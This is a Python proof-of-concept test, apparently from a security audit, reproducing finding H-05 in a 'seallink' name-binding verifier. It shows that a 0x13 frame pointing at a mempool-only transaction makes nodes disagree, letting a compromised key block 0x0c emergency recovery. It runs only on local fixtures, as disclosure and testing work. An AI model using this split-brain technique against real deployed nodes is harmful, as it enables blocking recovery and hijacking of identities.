#!/usr/bin/env python3
"""PoC H-05 (HIGH): Mempool-Resident `b2_reg_txid` on `0x13` Causes Cross-Node Split-Brain
and Lets Compromised `B_1` Block `0x0c` Emergency Recovery (D19-DEC-2).

When a confirmed `0x13` frame on `B_1` references an unconfirmed mempool transaction as `b2_reg_txid`:
  - Node A (tx in mempool -> present in `chain.txs` with `in_mempool: True`, NOT in `absent_txids`)
    hits `_validate_0x13_onchain:5943` -> returns `ORIGIN_STATUS_INCOMPLETE`, blocking `0x0c` rescue!
  - Node B (tx evicted from mempool -> `absent_txids`) treats `0x13` as inert -> promotes `B_2`!

Refs:
  - tools/seallink_verifier.py:5919-5943
  - tools/nc_rpc_adapter.py:2006-2011

Exit 0 iff reproduced (with positive and negative controls).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import build_draft11_suite as bd11
import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv


def main() -> int:
    v = sv.Tier1Verifier(require_jsonschema=True)
    rb = bd11._build_autonomous_origin_rebind_fixture("poc-h05", h_offer=749450, h_13=749500, h_act=None, tip_h=749900)
    v.trusted_origin_issuer_pins = rb["trusted_origin_issuer_pins"]

    # Compromised B_1 confirms a 0x13 at h_13=749500 pointing to an unconfirmed mempool tx `mem_b2_tx`
    mem_b2_tx = rm._h32("poc-h05-mempool-b2-reg")
    op13_mem = sl.encode_opreturn(0x13, rm._h32("poc-h05-fake-cid"), b2_reg_txid_hex=mem_b2_tx, b2_reg_vout=0, delay_blocks=144).hex()
    u13 = rb["chain"]["names"]["id/alice-v1"]["updates"][-1]
    u13["opreturn_hex"] = op13_mem
    rb["chain"]["txs"][u13["txid"]]["opreturn_hex"] = op13_mem

    # Disposer + Arbiter execute valid 0x0c recovery at h=749600 onto clean id/alice-rescue
    b_rec_pol = {"kind": "key", "pk": rm._kp("poc-h05-rescue")["comp"]}
    b_rec_reg = {"txid": rm._h32("poc-h05-rescue-reg"), "vout": 0}
    rb["chain"]["names"]["id/alice-rescue"] = sv.make_name_history(
        "id/alice-rescue", b_rec_reg, b_rec_pol, {"link": {"origin": rb["_oid"]}}, first_height=749580, update_height=749590
    )
    b_rec = {
        "binding_mode": "recovery",
        "genesis": rm.GENESIS_MAIN,
        "name": "id/alice-rescue",
        "network": "main",
        "next_recovery_policy": rb["_rec_pol"],
        "next_recovery_vout": 0,
        "origin_id": rb["_oid"],
        "owner_policy": b_rec_pol,
        "registration": b_rec_reg,
        "seq": 2,
        "supersedes_binding_id": sl.object_id(rb["_b1"]),
        "type": "seallink-name-binding/1",
    }
    tx_0c = rm._h32("poc-h05-0x0c")
    rb["chain"]["txs"][rb["_rec_seal_tx"]]["outputs"]["0"]["spent_by_txid"] = tx_0c
    rb["chain"]["txs"][tx_0c] = {
        "confirmed_height": 749600,
        "inputs": [rm.make_policy_input(rb["_rec_seal_tx"], 0, rb["_rec_pol"])],
        "opreturn_hex": sl.encode_opreturn(0x0C, sl.object_id(b_rec)).hex(),
        "outputs": {"0": {"script_pubkey_hex": sl.compile_script_policy(rb["_rec_pol"])[0].hex()}},
    }
    rb["origin_bundle"]["recovery_bindings"] = [b_rec]
    rb["origin_bundle"].pop("voluntary_rebind_bindings", None)

    # Negative control (Node B — mempool tx evicted -> RPC -5 -> absent_txids): 0x13 inert -> promotes id/alice-rescue!
    ch_node_b = copy.deepcopy(rb["chain"])
    ch_node_b["absent_txids"] = [mem_b2_tx]
    st_b, err_b = v.verify_origin_and_status(rb["origin_bundle"], sv.ChainView(rm.normalize_chain_fixture(ch_node_b)))
    assert err_b is None and st_b["effective_binding"]["name"] == "id/alice-rescue", (st_b, err_b)
    print(f"[NEG] Node B (mempool tx evicted -> absent_txids): 0x13 inert -> promotes {st_b['effective_binding']['name']}")

    # Positive control (Node A — mempool tx present in chain.txs with in_mempool=True):
    # Even though an unconfirmed tx CANNOT be confirmed at <= h_13, verifier refuses ORIGIN_STATUS_INCOMPLETE!
    ch_node_a = copy.deepcopy(rb["chain"])
    ch_node_a["txs"][mem_b2_tx] = {"in_mempool": True, "inputs": [], "outputs": {"0": {"script_pubkey_hex": "0014" + "11" * 20}}}
    st_a, err_a = v.verify_origin_and_status(rb["origin_bundle"], sv.ChainView(rm.normalize_chain_fixture(ch_node_a)))
    assert st_a is None and err_a == "ORIGIN_STATUS_INCOMPLETE", (st_a, err_a)
    print(f"[POS] Node A (b2_reg_txid in mempool): 0x0c rescue BLOCKED -> {err_a} (cross-node split-brain!)")

    print("PASS: H-05 reproduced cleanly.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
